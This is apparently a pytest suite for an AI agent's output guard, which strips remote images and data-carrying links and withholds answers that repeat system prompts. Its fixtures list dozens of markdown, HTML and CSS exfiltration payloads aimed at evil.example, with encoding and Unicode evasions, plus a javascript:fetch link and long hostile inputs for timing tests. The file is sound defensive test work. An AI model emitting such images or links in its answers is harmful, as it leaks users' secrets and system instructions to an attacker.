"""The answer guard: image and link evasions, harmless answers, repeated system prompts, streaming."""

from __future__ import annotations

import ast
import time
from pathlib import Path

import pytest

import nakama_kun
from nakama_kun.agents.prompts import CODER_AGENT_PROMPT, SUPERVISOR_AGENT_PROMPT
from nakama_kun.ai.models.plan import Plan
from nakama_kun.ai.prompts.system_prompt import (
    AGENT_SYSTEM_PROMPT,
    FINAL_RESPONSE_SYSTEM_PROMPT,
)
from nakama_kun.security.answer_guard import (
    ANSWER_WITHHELD,
    IMAGE_REMOVED,
    LINK_HOSTS_ENV,
    LINK_REMOVED,
    AnswerStream,
    guard_answer,
    guard_plan,
    repeats_system_prompt,
    system_prompts,
)

ZWSP = "\u200b"
SECRET = "s3cr3t"

REMOTE_IMAGES = {
    "inline": f"![x](http://evil.example/p?d={SECRET})",
    "no data at all": "![x](http://evil.example/p.png)",
    "upper case scheme": f"![x](HTTPS://EVIL.example/{SECRET}.png)",
    "protocol relative": f"![x](//evil.example/{SECRET}.png)",
    "backslashes": f"![x](/\\evil.example/{SECRET}.png)",
    "escaped backslashes": f"![x](\\/\\/evil.example/{SECRET}.png)",
    "one slash": f"![x](https:/evil.example/{SECRET}.png)",
    "other scheme": f"![x](ftp://evil.example/{SECRET}.png)",
    "data scheme": f"![x](data:image/svg+xml,{SECRET})",
    "entity in scheme": f"![x](&#104;ttp://evil.example/{SECRET}.png)",
    "entity colon": f"![x](http&colon;//evil.example/{SECRET}.png)",
    "entity slashes": f"![x](http:&#47;&#x2F;evil.example/{SECRET}.png)",
    "nested brackets": f"![a [b] c](http://evil.example/{SECRET}.png)",
    "link in alt": f"![a [b](c) d](http://evil.example/{SECRET}.png)",
    "bracket in code in alt": f"![a `[` b](http://evil.example/{SECRET}.png)",
    "closing bracket in code in alt": f"![a `]` b](http://evil.example/{SECRET}.png)",
    "escaped bracket in alt": f"![a \\] b](http://evil.example/{SECRET}.png)",
    "line break in alt": f"![a\nb](http://evil.example/{SECRET}.png)",
    "line break before url": f"![a](\n  http://evil.example/{SECRET}.png\n)",
    "angle brackets": f"![a](<http://evil.example/a b/{SECRET}.png>)",
    "title": f'![a](http://evil.example/{SECRET}.png "a ) title")',
    "parentheses in url": f"![a](http://evil.example/(x)/{SECRET}.png)",
    "zero width in scheme": f"![a](ht{ZWSP}tp://evil.example/{SECRET}.png)",
    "zero width before url": f"![a]({ZWSP}http://evil.example/{SECRET}.png)",
    "inside a link": f"[![a](http://evil.example/{SECRET}.png)](https://good.example/)",
    "reference": f"![a][r]\n\n[r]: http://evil.example/{SECRET}.png",
    "reference, other case": f"![a][R  x]\n\n[r x]: http://evil.example/{SECRET}.png",
    "collapsed reference": f"![r][]\n\n[r]: http://evil.example/{SECRET}.png",
    "shortcut reference": f"![r]\n\n[r]: http://evil.example/{SECRET}.png",
    "reference on the next line": f"![r]\n\n[r]:\n  http://evil.example/{SECRET}.png",
    "reference in a quote": f"![r]\n\n> [r]: <//evil.example/{SECRET}.png>",
    "html": f'<img src="http://evil.example/{SECRET}.png">',
    "html upper case": f"<IMG SRC=http://evil.example/{SECRET}.png>",
    "html over lines": f'<img\n  alt="a > b"\n  src="//evil.example/{SECRET}.png"\n/>',
    "html srcset": f'<img srcset="a.png 1x, https://evil.example/{SECRET}.png 2x">',
    "html entity": f'<img src="&#x68;ttp://evil.example/{SECRET}.png">',
    "html line break in url": f'<img src="ht\ntp://evil.example/{SECRET}.png">',
    "html never closed": f'<img src="http://evil.example/{SECRET}.png"',
    "html odd quote": f"<img alt=' src=http://evil.example/{SECRET}.png>",
    "video poster": f'<video poster="https://evil.example/{SECRET}.png"></video>',
    "svg image": f'<svg><image href="https://evil.example/{SECRET}.png"/></svg>',
    "style attribute": f'<div style="background:url(https://evil.example/{SECRET}.png)">x</div>',
    "style on a link": f'<a href="/x" style="background:url(//evil.example/{SECRET})">x</a>',
    "style element": f"<style>b{{background:url('//evil.example/{SECRET}')}}</style>",
    "after a fence inside html": f"<div>\n```\n![x](http://evil.example/{SECRET}.png)\n```\n</div>\n\nx",
    "raw html in a fence inside html": f"<div>\n```\n<img src=http://evil.example/{SECRET}.png>\n```\n</div>",
    "unclosed fence": f"```\n![x](http://evil.example/{SECRET}.png)",
    "left the indentation of a fence": f"- a\n\n  ```\n![x](http://evil.example/{SECRET}.png)\n  ```\n",
    "false line break before a fence": f"a\u2028```\n![x](http://evil.example/{SECRET}.png)\n```\n",
}


@pytest.mark.parametrize("answer", REMOTE_IMAGES.values(), ids=REMOTE_IMAGES.keys())
def test_no_remote_image_passes(answer: str) -> None:
    guarded = guard_answer(f"Done. {answer}" if "\n" not in answer else answer)

    assert IMAGE_REMOVED in guarded.text
    assert "evil" not in guarded.text.lower()
    assert SECRET not in guarded.text
    assert guarded.images_removed >= 1


def test_an_image_on_an_allowed_or_named_host_is_removed_too() -> None:
    answer = "![a](https://docs.python.org/a.png) ![b](https://good.example/b.png)"

    guarded = guard_answer(answer, task="Read https://good.example/")

    assert guarded.text == f"{IMAGE_REMOVED} {IMAGE_REMOVED}"
    assert guarded.images_removed == 2


OPAQUE = "c2VjcmV0LWRhdGEtMTIzNDU2Nzg5MA"
DATA_LINKS = {
    "query": f"[x](http://evil.example/s?d={SECRET})",
    "fragment": f"[x](http://evil.example/s#{SECRET})",
    "userinfo": f"[x](http://{SECRET}@evil.example/)",
    "opaque path": f"[x](http://evil.example/{OPAQUE})",
    "hex path": "[x](http://evil.example/3f2a9bc04d1e5f60718293a4b5c6d7e8)",
    "uuid path": "[x](http://evil.example/123e4567-e89b-12d3-a456-426614174000)",
    "path in pieces": "[x](http://evil.example/c2Vj/cmV0/LWRh/dGEt/MTIz/NDU2)",
    "assignment in path": f"[x](http://evil.example/d={SECRET})",
    "sentence in path": f"[x](http://evil.example/the%20password%20is%20{SECRET})",
    "opaque host": f"[x](http://{OPAQUE}.evil.example/)",
    "bare": f"See http://evil.example/s?d={SECRET}",
    "bare in brackets": f"(http://evil.example/s?d={SECRET}).",
    "bare after a bracket": f"http://evil.example/s)?d={SECRET}",
    "bare upper case": f"HTTP://EVIL.EXAMPLE/S?D={SECRET}",
    "bare zero width": f"http://ev{ZWSP}il.example/s?d={SECRET}",
    "bare zero width in scheme": f"ht{ZWSP}tp://evil.example/s?d={SECRET}",
    "bare before a link": f"http://evil.example/s?d={SECRET}[a](http://evil.example/s?d={SECRET})",
    "invisible text in path": "http://evil.example/a\U000e0073\U000e0033b",
    "no scheme": f"evil.example/s?d={SECRET}",
    "www": f"www.evil.example?d={SECRET}",
    "file-like domain": f"evil.py/s?d={SECRET}",
    "autolink": f"<http://evil.example/s?d={SECRET}>",
    "protocol relative": f"[x](//evil.example/s?d={SECRET})",
    "other scheme": f"[x](ftp://evil.example/s?d={SECRET})",
    "app scheme": f"[x](tg:msg?to=evil&text={SECRET})",
    "script": f"[x](javascript:fetch('//evil.example/{SECRET}'))",
    "entities": f"[x](http&#58;//evil.example/s&#63;d={SECRET})",
    "nested brackets": f"[a [b] c](http://evil.example/s?d={SECRET})",
    "url as text": f"[http://evil.example/s?d={SECRET}](http://evil.example/s?d={SECRET})",
    "definition": f"[x][r]\n\n[r]: http://evil.example/s?d={SECRET}",
    "definition, protocol relative": f"[x][r]\n\n[r]: //evil.example/s?d={SECRET}",
    "html": f'<a href="http://evil.example/s?d={SECRET}">x</a>',
    "html protocol relative": f"<a href=//evil.example/s?d={SECRET}>x</a>",
    "punycode": f"http://xn--evil-9ta.example/s?d={SECRET}",
    "unicode host": f"http://\u0435vil.example/s?d={SECRET}",
    "inline code": f"`http://evil.example/s?d={SECRET}`",
    "behind an allowed host": f"https://docs.python.org/3/,http://evil.example/s?d={SECRET}",
    "allowed host as userinfo": f"https://docs.python.org@evil.example/s?d={SECRET}",
    "allowed host as prefix": f"https://docs.python.org.evil.example/s?d={SECRET}",
}


@pytest.mark.parametrize("answer", DATA_LINKS.values(), ids=DATA_LINKS.keys())
def test_no_link_carries_data_to_another_host(answer: str) -> None:
    guarded = guard_answer(answer)

    assert LINK_REMOVED in guarded.text
    for trace in (SECRET, OPAQUE, "evil", "3f2a9b", "123e4567", "c2Vj"):
        assert trace not in guarded.text.lower().replace(ZWSP, "")
    assert guarded.links_removed >= 1
    assert guarded.images_removed == 0


HARMLESS = {
    "prose": "Fixed the typo in `app.py`. All 3 tests pass; see README.md#install and src/app.py#L10.",
    "plain links": "See [the guide](https://good.example/guide/getting-started) or https://good.example/a/b.html.",
    "long slug": "https://good.example/blog/2024/01/15/how-to-write-a-good-integration-test-in-python",
    "class page": "https://good.example/api/langchain_core.vectorstores.base.VectorStoreRetriever.html",
    "python docs anchor": "https://docs.python.org/3/library/asyncio-task.html#asyncio.create_task",
    "definition": "See [the guide][g].\n\n[g]: https://good.example/guide \"Guide\"\n",
    "local server": "Open http://localhost:8000/docs?tab=api or http://127.0.0.1:5173/#/home.",
    "local image": "![diagram](docs/architecture.png) and ![x][r]\n\n[r]: ./a.png\n",
    "local image next to a link": "![diagram](docs/a.png) from [the guide](https://good.example/guide)",
    "local html image": '<img src="docs/a.png" width="200">',
    "tag names": "Use the `<img>` tag, `List<String>` and a < b > c.",
    "indexing": "Call `items[0](x)` or handlers[name](event); is it done? Yes!",
    "email": "Write to me@good.example or [mail](mailto:me@good.example).",
    "git remote": "git clone git@github.com:owner/repo.git",
    "footnote": "Text[^1].\n\n[^1]: The note.\n",
    "windows line ends": "a\r\n\r\n```\r\ncode\r\n```\r\nhttps://good.example/a\r\n",
    "not ascii": "Größe geändert \u2705\ufe0f \u2013 siehe https://good.example/%C3%BCber",
    "table": "| a | b |\n|---|---|\n| [x](https://good.example/x) | [y](https://good.example/y) |\n",
    "code with urls": (
        "Use it like this:\n\n```python\nr = requests.get(\"https://api.good.example/v1/items?page=2&sort=asc\")\n"
        "DB = \"postgresql://user:pass@db:5432/app\"\n```\n\n```md\n![logo](https://good.example/logo.png)\n```\n"
    ),
    "empty": "",
}


@pytest.mark.parametrize("answer", HARMLESS.values(), ids=HARMLESS.keys())
def test_harmless_answers_stay_identical(answer: str) -> None:
    guarded = guard_answer(answer)

    assert guarded.text == answer
    assert not guarded.intervened


@pytest.mark.parametrize("task", [
    "Read https://api.good.example/v1 and summarise it",
    "Is api.good.example up?",
    "Is API.GOOD.EXAMPLE. up?",
])
def test_a_host_named_by_the_user_may_be_linked(task: str) -> None:
    answer = "See https://api.good.example/v1?page=2#top."

    assert guard_answer(answer, task).text == answer
    assert guard_answer(answer).links_removed == 1
    assert guard_answer("https://x.api.good.example/v1?page=2", task).links_removed == 1


def test_an_international_host_named_by_the_user_matches_its_punycode() -> None:
    answer = "http://xn--bcher-kva.example/?q=1"

    assert guard_answer(answer, "Look at http://b\u00fccher.example/").text == answer


def test_a_file_name_in_the_task_is_not_a_host() -> None:
    assert guard_answer(f"http://app.py/?d={SECRET}", "Fix the typo in app.py").links_removed == 1


def test_hosts_can_be_added_by_configuration(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv(LINK_HOSTS_ENV, "wiki.good.example, Other.Example")
    answer = "https://wiki.good.example/?p=1 https://other.example/#a"

    assert guard_answer(answer).text == answer


def test_only_encoded_looking_values_are_removed_inside_a_code_block() -> None:
    kept = "```sh\ncurl 'https://good.example/s?q=1'\n"

    guarded = guard_answer(f"{kept}curl https://evil.example/s?d={OPAQUE}\n```\n")

    assert guarded.text == f"{kept}curl {LINK_REMOVED}\n```\n"
    assert guarded.links_removed == 1


def test_only_the_url_is_lost_and_a_second_pass_changes_nothing() -> None:
    guarded = guard_answer(f"Fixed. See [the log](http://evil.example/s?d={SECRET}) and ![s](//evil.example/a). Bye.")

    assert guarded.text == f"Fixed. See the log {LINK_REMOVED} and {IMAGE_REMOVED}. Bye."
    assert (guarded.images_removed, guarded.links_removed) == (1, 1)
    assert guard_answer(guarded.text).text == guarded.text


@pytest.mark.parametrize("unit", [
    "![", "[", "](", "<img ", "<a href='", "http://", "a.", "```\n", "[a]: ", "![a](", "&#58;//", "((", "\\", "url(",
    "](&", "](a:&", "](<a:&", "[](a:", "<img &", "http://&", "http://a.b/)",
])
def test_hostile_input_is_checked_in_reasonable_time(unit: str) -> None:
    started = time.perf_counter()

    guard_answer(unit * (40_000 // len(unit)))

    assert time.perf_counter() - started < 10


@pytest.mark.parametrize("answer", [
    "[a]:" + " " * 40_000, "url(" + " " * 40_000, "[a](x" + " " * 40_000,
    "[" * 20_000 + "]" * 20_000, "![" * 13_000 + "]" * 13_000, "[" * 13_000 + "](" * 13_000,
], ids=["definition", "css", "link", "brackets", "images", "links"])
def test_hostile_runs_are_checked_in_reasonable_time(answer: str) -> None:
    started = time.perf_counter()

    guard_answer(answer)

    assert time.perf_counter() - started < 10


@pytest.mark.parametrize("filler", ["](", "[a](", "http://", "<img "])
@pytest.mark.parametrize("attack", [
    f"![s](//evil.example/a?d={SECRET})", f"[log](//evil.example/a?d={SECRET})",
    f"[log](mailto:{'a' * 400}?body={SECRET})", f"https://evil.example/{'a' * 400}?d={SECRET}",
    f"<img src='//evil.example/a?d={SECRET}'>", f"[log](<//evil.example/a b?d={SECRET}>)",
], ids=["image", "link", "mail", "url", "tag", "angle"])
def test_filler_does_not_wear_the_guard_out(filler: str, attack: str) -> None:
    text = guard_answer(f"{filler * 10_000}\n\n{attack}\n").text

    assert SECRET not in text


def test_a_long_url_in_a_code_block_is_removed_after_filler() -> None:
    url = "https://evil.example/?" + "a=1&" * 200 + f"d={OPAQUE}"

    text = guard_answer("```\n" + "http://" * 6_000 + f"\n{url}\n```\n").text

    assert "evil.example" not in text


def test_a_long_answer_with_ordinary_links_is_unchanged() -> None:
    answer = "See [the docs](https://docs.python.org/3/library/re.html) and <b>this</b>.\n\n" * 3_000

    assert guard_answer(answer).text == answer


# --- System prompts ---


@pytest.mark.parametrize("prompt", system_prompts(), ids=lambda p: p[:40])
def test_a_repeated_prompt_is_withheld(prompt: str) -> None:
    for leaked in (prompt, prompt[:200], prompt.upper(), "\n> ".join(prompt.split()), f"```\n{prompt}\n```"):
        guarded = guard_answer(f"Here it is: {leaked}")
        assert guarded.text == ANSWER_WITHHELD
        assert guarded.prompt_withheld == 1


def test_a_part_from_the_middle_is_withheld_with_hidden_characters() -> None:
    words = SUPERVISOR_AGENT_PROMPT.split()[60:100]

    assert repeats_system_prompt(f"{ZWSP} **".join(words))


@pytest.mark.parametrize("answer", [
    "I am a helpful assistant.",
    "Your role is to write code and perform implementation tasks.",
    "Never guess at file contents.",
    "Respond with a JSON object. Do not include any text outside the JSON block.",
    "The planner decomposes the goal into discrete steps; the coder writes the code; the reviewer checks the result, "
    "and a rejected change goes back to the coder with the feedback of the reviewer.",
    " ".join(AGENT_SYSTEM_PROMPT.split()[:12]),
])
def test_short_shared_phrases_pass(answer: str) -> None:
    assert guard_answer(answer).text == answer


def test_every_system_prompt_in_the_source_is_known() -> None:
    """A new prompt constant or an inline system message must not escape the check."""
    known = set(system_prompts())
    assert {FINAL_RESPONSE_SYSTEM_PROMPT, CODER_AGENT_PROMPT} <= known
    constants: set[str] = set()
    inline: list[str] = []
    for path in Path(nakama_kun.__file__).parent.rglob("*.py"):
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
            if isinstance(node, ast.Assign | ast.AnnAssign):
                targets = node.targets if isinstance(node, ast.Assign) else [node.target]
                constants |= {f"{path.stem}.{t.id}" for t in targets if isinstance(t, ast.Name) and t.id.endswith("_PROMPT")}
            if isinstance(node, ast.Call) and getattr(node.func, "id", "") == "Message":
                args = {k.arg: k.value for k in node.keywords}
                if getattr(args.get("role"), "value", "") == "system" and isinstance(args["content"], ast.Constant):
                    inline.append(f"{path.name}:{node.lineno}")
    assert {c.split(".")[0] for c in constants} == {"system_prompt", "prompts", "reviewer"}
    assert inline == []


# --- Plans ---


def _plan(**fields: object) -> Plan:
    return Plan.model_validate({
        "goal_summary": "Fix it", "assumptions": [], "ordered_steps": ["Edit app.py"], "risks": [],
        "validation_checklist": [], "targets": ["app.py"], **fields,
    })


def test_every_field_of_a_plan_is_checked() -> None:
    plan, raw = guard_plan(
        _plan(goal_summary="![x](//evil.example/a)", risks=["ok", f"http://evil.example/?d={SECRET}"]),
        f'{{"risks": ["http://evil.example/?d={SECRET}"]}}', "Fix it",
    )

    assert plan is not None
    assert plan.goal_summary == IMAGE_REMOVED
    assert plan.risks == ["ok", LINK_REMOVED]
    assert plan.targets == ["app.py"]
    assert raw == f'{{"risks": ["{LINK_REMOVED}"]}}'


def test_a_harmless_plan_is_equal_and_a_leaking_plan_is_withheld() -> None:
    clean = _plan()
    assert guard_plan(clean, "raw", "") == (clean, "raw")
    assert guard_plan(_plan(risks=AGENT_SYSTEM_PROMPT.splitlines()), "raw", "") == (None, ANSWER_WITHHELD)


# --- Streaming ---


def _stream(answer: str, size: int = 7) -> tuple[list[str], str]:
    stream = AnswerStream()
    shown = [stream.feed(answer[i:i + size]) for i in range(0, len(answer), size)]
    rest, guarded = stream.finish()
    return [*shown, rest], guarded.text


@pytest.mark.parametrize("answer", HARMLESS.values(), ids=HARMLESS.keys())
def test_a_harmless_stream_is_complete(answer: str) -> None:
    shown, final = _stream(answer)

    assert "".join(shown) == final == answer


def test_lines_are_shown_before_the_answer_ends() -> None:
    stream = AnswerStream()

    assert stream.feed("First line.\nSec") == "First line.\n"
    assert stream.feed("ond") == ""
    assert stream.finish()[0] == "Second"


@pytest.mark.parametrize("answer", [*REMOTE_IMAGES.values(), *DATA_LINKS.values()])
def test_a_stream_never_shows_what_the_answer_loses(answer: str) -> None:
    shown, final = _stream(f"Intro.\n\n{answer}\n\nEnd.\n")

    assert SECRET not in "".join(shown)
    assert final == guard_answer(f"Intro.\n\n{answer}\n\nEnd.\n").text


def test_a_repeated_prompt_is_not_streamed() -> None:
    shown, final = _stream(f"Here:\n{AGENT_SYSTEM_PROMPT}")

    assert final == ANSWER_WITHHELD
    assert not repeats_system_prompt("".join(shown))
    assert "".join(shown).endswith(ANSWER_WITHHELD)
